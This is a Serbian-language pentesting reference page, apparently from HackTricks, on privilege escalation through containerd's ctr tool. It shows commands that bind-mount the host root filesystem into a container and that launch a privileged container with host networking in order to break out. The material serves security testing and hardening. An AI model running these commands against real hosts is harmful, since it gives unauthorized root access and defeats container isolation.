# <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Ескалација привилегија у containerd-у (ctr)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Основне информације

Пратите следећу везу да бисте сазнали **где се `containerd` и `ctr` уклапају у контејнерски стек**:

{{#ref}}
container-security/runtimes-and-engines.md
{{#endref}}

## PE 1

Ако откријете да се на хосту налази команда `ctr`, CLI алат који долази у пакету са containerd-ом:<sup>[[1]](#references)</sup>

```bash
which ctr
/usr/bin/ctr
```

Можете да излистане слике познате containerd-у:<sup>[[2]](#references)</sup>

```bash
ctr image list
REF                                  TYPE                                                 DIGEST                                                                  SIZE      PLATFORMS   LABELS
registry:5000/alpine:latest application/vnd.docker.distribution.manifest.v2+json sha256:0565dfc4f13e1df6a2ba35e8ad549b7cb8ce6bccbc472ba69e3fe9326f186fe2 100.1 MiB linux/amd64 -
registry:5000/ubuntu:latest application/vnd.docker.distribution.manifest.v2+json sha256:ea80198bccd78360e4a36eb43f386134b837455dc5ad03236d97133f3ed3571a 302.8 MiB linux/amd64 -
```

Затим **покрените једну од тих слика тако што ћете коренски директоријум хоста рекурзивно повезати као bind mount на коренски директоријум контејнера**:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
ctr run --mount type=bind,src=/,dst=/,options=rbind -t registry:5000/ubuntu:latest ubuntu bash
```

## PE 2

Покрените контејнер у привилегованом режиму и проверите да ли је могуће изаћи из њега.\
Привилеговани контејнер можете покренути уз коришћење мрежног окружења хоста овако:<sup>[[5]](#references)[[6]](#references)</sup>

```bash
 ctr run --privileged --net-host -t registry:5000/modified-ubuntu:latest ubuntu bash
```

`--privileged` даје процесу ефективне Linux могућности позиваоца и уклања неколико контрола изолације, али могућност изласка из контејнера зависи од окружења; проверите то помоћу техника описаних на следећој страници:<sup>[[5]](#references)</sup>

{{#ref}}
container-security/
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Увод у containerd](https://github.com/containerd/containerd/blob/main/docs/getting-started.md)
- [2] [Имплементација команде ctr image](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/images/images.go)
- [3] [Имплементација команде ctr run](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/run/run.go)
- [4] [Документација о дељеним подстаблима Linux језгра](https://docs.kernel.org/filesystems/sharedsubtree.html)
- [5] [OCI пакет за containerd: `WithPrivileged`](https://pkg.go.dev/github.com/containerd/containerd%40v1.7.33/oci)
- [6] [Опције команде `ctr` за containerd](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/commands.go)

{{#include ../../banners/hacktricks-training.md}}
